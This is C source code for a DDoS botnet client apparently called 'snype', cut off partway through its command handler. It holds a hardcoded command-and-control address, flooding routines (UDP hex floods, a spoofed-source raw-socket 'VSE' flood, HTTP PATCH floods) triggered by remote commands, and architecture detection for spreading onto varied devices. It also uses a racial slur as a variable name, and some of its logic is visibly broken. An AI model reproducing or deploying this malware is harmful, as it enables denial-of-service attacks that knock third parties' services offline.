#include <stdlib.h>
#include <stdarg.h>
#include <stdio.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <netdb.h>
#include <signal.h>
#include <strings.h>
#include <string.h>
#include <sys/utsname.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <netinet/ip.h>
#include <netinet/udp.h>
#include <netinet/tcp.h>
#include <sys/wait.h>
#include <sys/ioctl.h>
#include <net/if.h>
#define SERVER_LIST_SIZE (sizeof(commServer) / sizeof(unsigned char *))
#define PAD_RIGHT 1
#define PAD_ZERO 2
#define PRINT_BUF_LEN 12

char snype[80];
unsigned char *commServer[] = {"147.135.248.108:158"}; //ip:botbort
//snype Bot made by: snoopy wyn.#8652 https://www.youtube.com/c/snoopyy
//snype exploit arch for cnc by snoopy wyn.#8652
//snype cnc by: Baba / wy
/*
version 1.0 
beta test of v b exit by: wy v 1.1 date set on beta v b 1.1
*/
//ok lets get this head bois!
const char *useragents[] = {
"Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.3359.117 Safari/537.36",//Chrome v66 Windows Computer Very common	
"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/70.0.3538.102 Safari/537.36",//Chrome v70 Windows Computer Very common
"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.3359.117 Safari/537.36",//Chrome v66 Windows Computer Very common	
};

int initConnection();
void makeRandomStr(unsigned char *buf, int length);
int sockprintf(int sock, char *formatStr, ...);
char *inet_ntoa(struct in_addr in);
int mainCommSock = 0, currentServer = -1, gotIP = 0;
uint32_t *pids;
uint64_t numpids = 0;
struct in_addr ourIP;
#define PHI 0x9e3779b9
static uint32_t Q[4096], c = 362436;
unsigned char macAddress[6] = {0};

void init_rand(uint32_t x)
{
        int i;

        Q[0] = x;
        Q[1] = x + PHI;
        Q[2] = x + PHI + PHI;

        for (i = 3; i < 4096; i++) Q[i] = Q[i - 3] ^ Q[i - 2] ^ PHI ^ i;
}
uint32_t rand_cmwc(void)
{
        uint64_t t, a = 18782LL;
        static uint32_t i = 4095;
        uint32_t x, r = 0xfffffffe;
        i = (i + 1) & 4095;
        t = a * Q[i] + c;
        c = (uint32_t)(t >> 32);
        x = t + c;
        if (x < c) {
                x++;
                c++;
        }
        return (Q[i] = r - x);
}
in_addr_t getRandomIP(in_addr_t netmask) {
        in_addr_t tmp = ntohl(ourIP.s_addr) & netmask;
        return tmp ^ ( rand_cmwc() & ~netmask);
}
unsigned char *fdgets(unsigned char *buffer, int bufferSize, int fd)
{
    int got = 1, total = 0;
    while(got == 1 && total < bufferSize && *(buffer + total - 1) != '\n') { got = read(fd, buffer + total, 1); total++; }
    return got == 0 ? NULL : buffer;
}
int getOurIP()
{
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if(sock == -1) return 0;

    struct sockaddr_in serv;
    memset(&serv, 0, sizeof(serv));
    serv.sin_family = AF_INET;
    serv.sin_addr.s_addr = inet_addr("8.8.8.8");
    serv.sin_port = htons(53);

    int err = connect(sock, (const struct sockaddr*) &serv, sizeof(serv));
    if(err == -1) return 0;

    struct sockaddr_in name;
    socklen_t namelen = sizeof(name);
    err = getsockname(sock, (struct sockaddr*) &name, &namelen);
    if(err == -1) return 0;

    ourIP.s_addr = name.sin_addr.s_addr;
    int cmdline = open("/proc/net/route", O_RDONLY);
    char linebuf[4096];
    while(fdgets(linebuf, 4096, cmdline) != NULL)
    {
        if(strstr(linebuf, "\t00000000\t") != NULL)
        {
            unsigned char *pos = linebuf;
            while(*pos != '\t') pos++;
            *pos = 0;
            break;
        }
        memset(linebuf, 0, 4096);
    }
    close(cmdline);

    if(*linebuf)
    {
        int i;
        struct ifreq ifr;
        strcpy(ifr.ifr_name, linebuf);
        ioctl(sock, SIOCGIFHWADDR, &ifr);
        for (i=0; i<6; i++) macAddress[i] = ((unsigned char*)ifr.ifr_hwaddr.sa_data)[i];
    }

    close(sock);
}
void trim(char *str)
{
        int i;
        int begin = 0;
        int end = strlen(str) - 1;

        while (isspace(str[begin])) begin++;

        while ((end >= begin) && isspace(str[end])) end--;
        for (i = begin; i <= end; i++) str[i - begin] = str[i];

        str[i - begin] = '\0';
}

static void printchar(unsigned char **str, int c)
{
        if (str) {
                **str = c;
                ++(*str);
        }
        else (void)write(1, &c, 1);
}

static int prints(unsigned char **out, const unsigned char *string, int width, int pad)
{//Bot made by: snoopy wyn.#8652 
        register int pc = 0, padchar = ' ';

        if (width > 0) {
                register int len = 0;
                register const unsigned char *ptr;
                for (ptr = string; *ptr; ++ptr) ++len;
                if (len >= width) width = 0;
                else width -= len;//Bot made by: snoopy wyn.#8652 
                if (pad & PAD_ZERO) padchar = '0';
        }
        if (!(pad & PAD_RIGHT)) {
                for ( ; width > 0; --width) {
                        printchar (out, padchar);
                        ++pc;
                }
        }
        for ( ; *string ; ++string) {
                printchar (out, *string);
                ++pc;
        }
        for ( ; width > 0; --width) {
                printchar (out, padchar);
                ++pc;
        }

        return pc;
}

static int printi(unsigned char **out, int i, int b, int sg, int width, int pad, int letbase)
{
        unsigned char print_buf[PRINT_BUF_LEN];
        register unsigned char *s;
        register int t, neg = 0, pc = 0;
        register unsigned int u = i;

        if (i == 0) {
                print_buf[0] = '0';
                print_buf[1] = '\0';
                return prints (out, print_buf, width, pad);
        }//Bot made by: snoopy wyn.#8652 

        if (sg && b == 10 && i < 0) {
                neg = 1;
                u = -i;
        }

        s = print_buf + PRINT_BUF_LEN-1;
        *s = '\0';

        while (u) {
                t = u % b;
                if( t >= 10 )
                t += letbase - '0' - 10;
                *--s = t + '0';
                u /= b;
        }

        if (neg) {
                if( width && (pad & PAD_ZERO) ) {
                        printchar (out, '-');
                        ++pc;
                        --width;
                }
                else {
                        *--s = '-';
                }
        }

        return pc + prints (out, s, width, pad);
}

static int print(unsigned char **out, const unsigned char *format, va_list args )
{
        register int width, pad;
        register int pc = 0;
        unsigned char scr[2];

        for (; *format != 0; ++format) {
                if (*format == '%') {
                        ++format;
                        width = pad = 0;
                        if (*format == '\0') break;
                        if (*format == '%') goto out;
                        if (*format == '-') {
                                ++format;
                                pad = PAD_RIGHT;
                        }
                        while (*format == '0') {
                                ++format;
                                pad |= PAD_ZERO;
                        }
                        for ( ; *format >= '0' && *format <= '9'; ++format) {
                                width *= 10;
                                width += *format - '0';
                        }
                        if( *format == 's' ) {
                                register char *s = (char *)va_arg( args, int );
                                pc += prints (out, s?s:"(null)", width, pad);
                                continue;
                        }
                        if( *format == 'd' ) {
                                pc += printi (out, va_arg( args, int ), 10, 1, width, pad, 'a');
                                continue;
                        }
                        if( *format == 'x' ) {
                                pc += printi (out, va_arg( args, int ), 16, 0, width, pad, 'a');
                                continue;
                        }
                        if( *format == 'X' ) {
                                pc += printi (out, va_arg( args, int ), 16, 0, width, pad, 'A');
                                continue;
                        }
                        if( *format == 'u' ) {
                                pc += printi (out, va_arg( args, int ), 10, 0, width, pad, 'a');
                                continue;
                        }
                        if( *format == 'c' ) {
                                scr[0] = (unsigned char)va_arg( args, int );
                                scr[1] = '\0';
                                pc += prints (out, scr, width, pad);
                                continue;
                        }
                }
                else {
out:
                        printchar (out, *format);
                        ++pc;
                }
        }
        if (out) **out = '\0';
        va_end( args );
        return pc;
}
int sockprintf(int sock, char *formatStr, ...)
{
        unsigned char *textBuffer = malloc(2048);
        memset(textBuffer, 0, 2048);
        char *orig = textBuffer;
        va_list args;
        va_start(args, formatStr);
        print(&textBuffer, formatStr, args);
        va_end(args);
        orig[strlen(orig)] = '\n';
        int q = send(sock,orig,strlen(orig), MSG_NOSIGNAL);
        free(orig);
        return q;
}

int getHost(unsigned char *toGet, struct in_addr *i)
{
        struct hostent *h;
        if((i->s_addr = inet_addr(toGet)) == -1) return 1;
        return 0;//Bot made by:snoopy wyn.#8652 
}

void makeRandomStr(unsigned char *buf, int length)
{
        int i = 0;
        for(i = 0; i < length; i++) buf[i] = (rand_cmwc()%(91-65))+65;
}

int recvLine(int socket, unsigned char *buf, int bufsize)
{
        memset(buf, 0, bufsize);
        fd_set myset;
        struct timeval tv;
        tv.tv_sec = 30;
        tv.tv_usec = 0;
        FD_ZERO(&myset);
        FD_SET(socket, &myset);
        int selectRtn, retryCount;
        if ((selectRtn = select(socket+1, &myset, NULL, &myset, &tv)) <= 0) {
                while(retryCount < 10)
                {
                        tv.tv_sec = 30;
                        tv.tv_usec = 0;
                        FD_ZERO(&myset);
                        FD_SET(socket, &myset);
                        if ((selectRtn = select(socket+1, &myset, NULL, &myset, &tv)) <= 0) {
                                retryCount++;
                                continue;
                        }
                        break;
                }
        }
        unsigned char tmpchr;
        unsigned char *cp;
        int count = 0;
        cp = buf;
        while(bufsize-- > 1)
        {
                if(recv(mainCommSock, &tmpchr, 1, 0) != 1) {
                        *cp = 0x00;
                        return -1;
                }
                *cp++ = tmpchr;
                if(tmpchr == '\n') break;
                count++;
        }
        *cp = 0x00;
        return count;
}

int connectTimeout(int fd, char *host, int port, int timeout)
{
        struct sockaddr_in dest_addr;
        fd_set myset;
        struct timeval tv;
        socklen_t lon;

        int valopt;
        long arg = fcntl(fd, F_GETFL, NULL);
        arg |= O_NONBLOCK;
        fcntl(fd, F_SETFL, arg);

        dest_addr.sin_family = AF_INET;
        dest_addr.sin_port = htons(port);
        if(getHost(host, &dest_addr.sin_addr)) return 0;
        memset(dest_addr.sin_zero, '\0', sizeof dest_addr.sin_zero);
        int res = connect(fd, (struct sockaddr *)&dest_addr, sizeof(dest_addr));

        if (res < 0) {
                if (errno == EINPROGRESS) {
                        tv.tv_sec = timeout;
                        tv.tv_usec = 0;
                        FD_ZERO(&myset);
                        FD_SET(fd, &myset);
                        if (select(fd+1, NULL, &myset, NULL, &tv) > 0) {
                                lon = sizeof(int);
                                getsockopt(fd, SOL_SOCKET, SO_ERROR, (void*)(&valopt), &lon);
                                if (valopt) return 0;
                        }
                        else return 0;
                }
                else return 0;
        }

        arg = fcntl(fd, F_GETFL, NULL);
        arg &= (~O_NONBLOCK);
        fcntl(fd, F_SETFL, arg);

        return 1;
}

int listFork()
{
        uint32_t parent, *newpids, i;
        parent = fork();
        if (parent <= 0) return parent;
        numpids++;
        newpids = (uint32_t*)malloc((numpids + 1) * 4);
        for (i = 0; i < numpids - 1; i++) newpids[i] = pids[i];
        newpids[numpids - 1] = parent;
        free(pids);
        pids = newpids;
        return parent;
}

unsigned short csum (unsigned short *buf, int count)
{
        register uint64_t sum = 0;
        while( count > 1 ) { sum += *buf++; count -= 2; }
        if(count > 0) { sum += *(unsigned char *)buf; }
        while (sum>>16) { sum = (sum & 0xffff) + (sum >> 16); }
        return (uint16_t)(~sum);
}

void cck(unsigned char *ip, int port, int secs, int packetsize) 
{
        int std_hex;
        std_hex = socket(AF_INET, SOCK_DGRAM, 0);
        time_t start = time(NULL);
        struct sockaddr_in sin;
        struct hostent *hp;
        hp = gethostbyname(ip);
        bzero((char*) &sin,sizeof(sin));
        bcopy(hp->h_addr, (char *) &sin.sin_addr, hp->h_length);
        sin.sin_family = hp->h_addrtype;
        sin.sin_port = port;
        unsigned int a = 0;
        while(1)
        {  
                char *hexstring[] = {"/x03/x23/x07/x82/x05/x84/x03/x23/x07/x82/x05/x84/x03/x23/x07/x82/x05/x84/x03/x23/x07/x82/x05/x84/x03/x23/x07/x82/x05/x84/x03/x23/x07/x82/x05/x84/x03/x23/x07/x82/x05/x84/x03/x23/x07/x82/x05/x84"};
                if (a >= 50)
                {
                        send(std_hex, hexstring, packetsize, 0);
                        connect(std_hex,(struct sockaddr *) &sin, sizeof(sin));
                        if (time(NULL) >= start + secs)
                        {
                                close(std_hex);
                                _exit(0);
                        }
                        a = 0;
                }
                a++;
        }
}
//% rand packet each timeout wyn.
	void SendSTDHEX(unsigned char *ip, int port, int secs)
	{
	int std_packet;
    int ehhehehe;
    srand(time(NULL));
    ehhehehe = rand() % 60;
    if(ehhehehe < 20) {
     std_packet = 787;
    }
        else if(20 < ehhehehe < 40) {
     std_packet = 887;
    }
        else if(40 < ehhehehe < 60) {
     std_packet = 987;
    }
	int std_hex;
	std_hex = socket(AF_INET, SOCK_DGRAM, 0);
	time_t start = time(NULL);
	struct sockaddr_in sin;
	struct hostent *hp;
    unsigned char *hexstring = malloc(1024);
    memset(hexstring, 0, 1024);
	hp = gethostbyname(ip);
	bzero((char*) &sin,sizeof(sin));
	bcopy(hp->h_addr, (char *) &sin.sin_addr, hp->h_length);
	sin.sin_family = hp->h_addrtype;
	sin.sin_port = port;
	unsigned int a = 0;
	while(1)
	{
        char *rhexstring[] = {
		"\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x3f",
		"\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x68\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x68\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x68\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x68\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x68\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x68\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x68\x3f\x3f",
		"\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x72\x3f\x61\x3f\x6e\x3f\x64\x3f\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x72\x3f\x61\x3f\x6e\x3f\x64\x3f\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x72\x3f\x61\x3f\x6e\x3f\x64\x3f\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x72\x3f\x61\x3f\x6e\x3f\x64\x3f\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x72\x3f\x61\x3f\x6e\x3f\x64\x3f\x3f\x3f\x3f\x3f\x73\x3f\x74\x64\x3f\x3f\x72\x3f\x61\x3f\x6e\x3f\x64\x3f\x3f\x3f",
        };
        if (a >= 50)
        {
            hexstring = rhexstring[rand() % (sizeof(rhexstring) / sizeof(char *))];
            send(std_hex, hexstring, std_packet, 0);
            connect(std_hex,(struct sockaddr *) &sin, sizeof(sin));
            if (time(NULL) >= start + secs)
            {
                close(std_hex);
                _exit(0);
            }
            a = 0;
        }
        a++;
    }
}
	int socket_connect(char *host, in_port_t port) {
	struct hostent *hp;
	struct sockaddr_in addr;
	int on = 1, sock;     
	if ((hp = gethostbyname(host)) == NULL) return 0;
	bcopy(hp->h_addr, &addr.sin_addr, hp->h_length);
	addr.sin_port = htons(port);
	addr.sin_family = AF_INET;
	sock = socket(PF_INET, SOCK_STREAM, IPPROTO_TCP);
	setsockopt(sock, IPPROTO_TCP, TCP_NODELAY, (const char *)&on, sizeof(int));
	if (sock == -1) return 0;
	if (connect(sock, (struct sockaddr *)&addr, sizeof(struct sockaddr_in)) == -1) return 0;
	return sock;
}                                    
//random vse hex made by snoopy wyn.  
void makevsepacket(struct iphdr *iph, uint32_t dest, uint32_t source, uint8_t protocol, int packetSize)
{
    char *vse_payload;
    int vse_payload_len;
    int vserand;
    srand(time(NULL));
    vserand = rand() % 60;
    if(vserand < 20) {
     vse_payload = "\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f", &vse_payload_len;
    }
        else if(20 < vserand < 40) {
     vse_payload = "\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x72\x3f\x61\x3f\x6e\x3f\x64\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x72\x3f\x61\x3f\x6e\x3f\x64\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x72\x3f\x61\x3f\x6e\x3f\x64\x3f", &vse_payload_len;
    }
        else if(40 < vserand < 60) {
     vse_payload = "\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x68\x3f\x65\x3f\x78\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x68\x3f\x65\x3f\x78\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x68\x3f\x65\x3f\x78\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x68\x3f\x65\x3f\x78\x3f", &vse_payload_len;
    }

        iph->ihl = 5;
        iph->version = 4;
        iph->tos = 0;
        iph->tot_len = sizeof(struct iphdr) + packetSize + vse_payload_len;
        iph->id = rand_cmwc();
        iph->frag_off = 0;
        iph->ttl = MAXTTL;
        iph->protocol = protocol;
        iph->check = 0;
        iph->saddr = source;
        iph->daddr = dest;
}
void vseattack(unsigned char *target, int port, int timeEnd, int spoofit, int packetsize, int pollinterval, int sleepcheck, int sleeptime)
{
    char *vse_payload;
    int vse_payload_len;
    int vserand;
    srand(time(NULL));
    vserand = rand() % 60;
    if(vserand < 20) {
     vse_payload = "\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f", &vse_payload_len;
    }
        else if(20 < vserand < 40) {
     vse_payload = "\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x72\x3f\x61\x3f\x6e\x3f\x64\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x72\x3f\x61\x3f\x6e\x3f\x64\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x72\x3f\x61\x3f\x6e\x3f\x64\x3f", &vse_payload_len;
    }
        else if(40 < vserand < 60) {
     vse_payload = "\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x68\x3f\x65\x3f\x78\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x68\x3f\x65\x3f\x78\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x68\x3f\x65\x3f\x78\x3f\x3f\x76\x3f\x73\x3f\x65\x3f\x3f\x68\x3f\x65\x3f\x78\x3f", &vse_payload_len;//Bot made by: snoopy wyn.#8652 
    }
    
	struct sockaddr_in dest_addr;
	dest_addr.sin_family = AF_INET;
	if(port == 0) dest_addr.sin_port = rand_cmwc();
	else dest_addr.sin_port = htons(port);
	if(getHost(target, &dest_addr.sin_addr)) return;
	memset(dest_addr.sin_zero, '\0', sizeof dest_addr.sin_zero);
	register unsigned int pollRegister;
	pollRegister = pollinterval;
	if(spoofit == 32) {
	int sockfd = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
	if(!sockfd) {
	return;
	}
	unsigned char *buf = (unsigned char *)malloc(packetsize + 1);
	if(buf == NULL) return;//wyn 
	memset(buf, 0, packetsize + 1);
	makeRandomStr(buf, packetsize);
	int end = time(NULL) + timeEnd;
	register unsigned int i = 0;
	register unsigned int ii = 0;
	while(1) {
	sendto(sockfd, buf, packetsize, 0, (struct sockaddr *)&dest_addr, sizeof(dest_addr));
	if(i == pollRegister) {
	if(port == 0) dest_addr.sin_port = rand_cmwc();
	if(time(NULL) > end) break;
	i = 0;
	continue;
					}
	i++;
	if(ii == sleepcheck) {
	usleep(sleeptime*1000);
	ii = 0;//wyn
	continue;
					}
	ii++;
			}
			} else {
	int sockfd = socket(AF_INET, SOCK_RAW, IPPROTO_UDP);
	if(!sockfd) {
	return;
				}
	int tmp = 1;
	if(setsockopt(sockfd, IPPROTO_IP, IP_HDRINCL, &tmp, sizeof (tmp)) < 0) {
	return;
				}
	int counter = 50;
	while(counter--) {
	srand(time(NULL) ^ rand_cmwc());
				}
	in_addr_t netmask;
	if ( spoofit == 0 ) netmask = ( ~((in_addr_t) -1) );
	else netmask = ( ~((1 << (32 - spoofit)) - 1) );
	unsigned char packet[sizeof(struct iphdr) + sizeof(struct udphdr) + packetsize];
	struct iphdr *iph = (struct iphdr *)packet;
	struct udphdr *udph = (void *)iph + sizeof(struct iphdr);
	makevsepacket(iph, dest_addr.sin_addr.s_addr, htonl( getRandomIP(netmask) ), IPPROTO_UDP, sizeof(struct udphdr) + packetsize);
	udph->len = htons(sizeof(struct udphdr) + packetsize + vse_payload_len);
	udph->source = rand_cmwc();
	udph->dest = (port == 0 ? rand_cmwc() : htons(port));
	udph->check = 0;
	udph->check = (iph, udph, udph->len, sizeof (struct udphdr) + sizeof (uint32_t) + vse_payload_len);
	makeRandomStr((unsigned char*)(((unsigned char *)udph) + sizeof(struct udphdr)), packetsize);
	iph->check = csum ((unsigned short *) packet, iph->tot_len);
	int end = time(NULL) + timeEnd;
	register unsigned int i = 0;
	register unsigned int ii = 0;
	while(1) {
	sendto(sockfd, packet, sizeof (struct iphdr) + sizeof (struct udphdr) + sizeof (uint32_t) + vse_payload_len, sizeof(packet), (struct sockaddr *)&dest_addr, sizeof(dest_addr));
	udph->source = rand_cmwc();
	udph->dest = (port == 0 ? rand_cmwc() : htons(port));
	iph->id = rand_cmwc();
	iph->saddr = htonl( getRandomIP(netmask) );
	iph->check = csum ((unsigned short *) packet, iph->tot_len);
	if(i == pollRegister) {
	if(time(NULL) > end) break;
	i = 0;
	continue;
			}
	i++;
	if(ii == sleepcheck) {
	usleep(sleeptime*1000);
	ii = 0;
	continue;
				}
	ii++;
			}
		}
	}

//random http patch hex by snoopy wyn.
//request patch
//user agent 1 / 3 rand
//hex string 1 / 3 rand 
//connection closed!	
	void SendHttpRand(char *host, in_port_t port, int timeEnd, int power) {
	int socket, i, end = time(NULL) + timeEnd, sendIP = 0;
	char request[512], buffer[1];
	unsigned char *hexhttp = malloc(1024);
    memset(hexhttp, 0, 1024);
	for (i = 0; i < power; i++) {
		sprintf(request, "PATCH /%s HTTP/1.1\r\nHost: %s\r\nUser-Agent: %s\r\nConnection: close\r\n\r\n", hexhttp, host, useragents[(rand() % 36)]);
		if (fork()) {
			while (end > time(NULL)) {
				 char *myrandomhex[] = {
		"\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x3f\x66\x3f\x6c\x3f\x6f\x3f\x6f\x3f\x64\x3f\x3f\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x3f\x66\x3f\x6c\x3f\x6f\x3f\x6f\x3f\x64\x3f\x3f\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x3f\x66\x3f\x6c\x3f\x6f\x3f\x6f\x3f\x64\x3f\x3f\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x3f\x66\x3f\x6c\x3f\x6f\x3f\x6f\x3f\x64\x3f\x3f\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x3f\x66\x3f\x6c\x3f\x6f\x3f\x6f\x3f\x64\x3f\x3f\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x3f\x66\x3f\x6c\x3f\x6f\x3f\x6f\x3f\x64\x3f\x3f",
		"\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x3f\x68\x3f\x65\x3f\x78\x3f\x3f\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x3f\x68\x3f\x65\x3f\x78\x3f\x3f\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x3f\x68\x3f\x65\x3f\x78\x3f\x3f\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x3f\x66\x3f\x6c\x3f\x6f\x3f\x6f\x3f\x64\x3f\x3f\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x3f\x66\x3f\x6c\x3f\x6f\x3f\x6f\x3f\x64\x3f\x3f\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x3f\x66\x3f\x6c\x3f\x6f\x3f\x6f\x3f\x64\x3f\x3f",//wyn
        "\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x72\x3f\x61\x3f\x6e\x3f\x64\x3f\x3f\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x72\x3f\x61\x3f\x6e\x3f\x64\x3f\x3f\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x72\x3f\x61\x3f\x6e\x3f\x64\x3f\x3f\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x3f\x66\x3f\x6c\x3f\x6f\x3f\x6f\x3f\x64\x3f\x3f\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x3f\x66\x3f\x6c\x3f\x6f\x3f\x6f\x3f\x64\x3f\x3f\x3f\x3f\x68\x3f\x74\x3f\x74\x3f\x70\x3f\x3f\x66\x3f\x6c\x3f\x6f\x3f\x6f\x3f\x64\x3f\x3f",
        };
				socket = socket_connect(host, port);
				if (socket != 0) {
					hexhttp = myrandomhex[rand() % (sizeof(myrandomhex) / sizeof(char *))];
					write(socket, request, strlen(request));//wyn
					read(socket, buffer, 1);
					close(socket);
				}
			}
			exit(0);
		}
	}
}
//arch join 10 wyn.
char *getArch() {
    #if defined(__x86_64__) || defined(_M_X64)
    return "x86_64";
    #elif defined(i386) || defined(__i386__) || defined(__i386) || defined(_M_IX86)
    return "x86_32";
    #elif defined(__ARM_ARCH_2__) || defined(__ARM_ARCH_3__) || defined(__ARM_ARCH_3M__) || defined(__ARM_ARCH_4T__) || defined(__TARGET_ARM_4T)
    return "ARM4";
    #elif defined(__ARM_ARCH_5_) || defined(__ARM_ARCH_5E_)
    return "ARM5"
    #elif defined(__ARM_ARCH_6T2_) || defined(__ARM_ARCH_6T2_) ||defined(__ARM_ARCH_6__) || defined(__ARM_ARCH_6J__) || defined(__ARM_ARCH_6K__) || defined(__ARM_ARCH_6Z__) || defined(__ARM_ARCH_6ZK__) || defined(__aarch64__)
    return "ARM6";
    #elif defined(mips) || defined(__mips__) || defined(__mips)
    return "MIPS";
    #elif defined(mipsel) || defined (__mipsel__) || defined (__mipsel) || defined (_mipsel)
    return "MPSL";
    #elif defined(__powerpc) || defined(__powerpc__) || defined(__powerpc64__) || defined(__POWERPC__) || defined(__ppc__) || defined(__ppc64__) || defined(__PPC__) || defined(__PPC64__) || defined(_ARCH_PPC) || defined(_ARCH_PPC64)
    return "PPC";
    #elif defined(__sparc__) || defined(__sparc)
    return "SPC";
    #else
    return "idk";
    #endif
}

void processCmd(int argc, unsigned char *argv[])
{


    if (!strcmp(argv[0], "PATCH"))
    {
        if (argc < 4 || atoi(argv[2]) > 10000 || atoi(argv[3]) < 1) return;
        if (listFork()) return;
        SendHttpRand(argv[1], atoi(argv[2]), atoi(argv[3]), atoi(argv[4]));
        exit(0);
    }


        if(!strcmp(argv[0], "SVH"))
    {
        if(argc < 4 || atoi(argv[2]) < 1 || atoi(argv[3]) < 1 || atoi(argv[4]) < 1)
        {
            return;
        }
        unsigned char *ip = argv[1];
        int port = atoi(argv[2]);
        int time = atoi(argv[3]);
        int packetsize = atoi(argv[4]);
        if(strstr(ip, ",") != NULL)
        {
            unsigned char *hi = strtok(ip, ",");
            while(hi != NULL)
            {
                if(!listFork())
                {
                    cck(hi, port, time, packetsize);
                    _exit(0);
                }
                hi = strtok(NULL, ",");
            }
        } else {
            if (listFork()) { return; }
            cck(ip, port, time, packetsize);
            _exit(0);
        }
    }

		if(!strcmp(argv[0], "XSE")) {
            if(argc < 6 || atoi(argv[3]) == -1 || atoi(argv[2]) == -1 || atoi(argv[4]) == -1 || atoi(argv[5]) == -1 || atoi(argv[5]) > 65536 || atoi(argv[5]) > 65500 || atoi(argv[4]) > 32 || (argc == 7 && atoi(argv[6]) < 1)) {
            return;
            }
            unsigned char *ip = argv[1];
            int port = atoi(argv[2]);
            int time = atoi(argv[3]);
            int spoofed = atoi(argv[4]);
            int packetsize = atoi(argv[5]);
            int pollinterval = (argc > 6 ? atoi(argv[6]) : 1000);
            int sleepcheck = (argc > 7 ? atoi(argv[7]) : 1000000);
            int sleeptime = (argc > 8 ? atoi(argv[8]) : 0);
            if(strstr(ip, ",") != NULL) {
                unsigned char *hi = strtok(ip, ",");
                while(hi != NULL) {
                    if(!listFork()) {
                        vseattack(hi, port, time, spoofed, packetsize, pollinterval, sleepcheck, sleeptime);
                        _exit(0);
                    }
                    hi = strtok(NULL, ",");
                }
            } else {
                if (!listFork()){
                vseattack(ip, port, time, spoofed, packetsize, pollinterval, sleepcheck, sleeptime);
                _exit(0);
            }
        }
        return;
        }
        if(!strcmp(argv[0], "XTD"))
	    {
		if(argc < 4 || atoi(argv[2]) < 1 || atoi(argv[3]) < 1)
		{
			return;
		}
		unsigned char *ip = argv[1];
		int port = atoi(argv[2]);
		int time = atoi(argv[3]);
		if(strstr(ip, ",") != NULL)
		{
			unsigned char *niggas = strtok(ip, ",");
			while(niggas != NULL)
			{
				if(!listFork())
				{
					SendSTDHEX(niggas, port, time);
					_exit(0);
				}
				niggas = strtok(NULL, ",");
			}
		} else {
			if (listFork()) { return; }
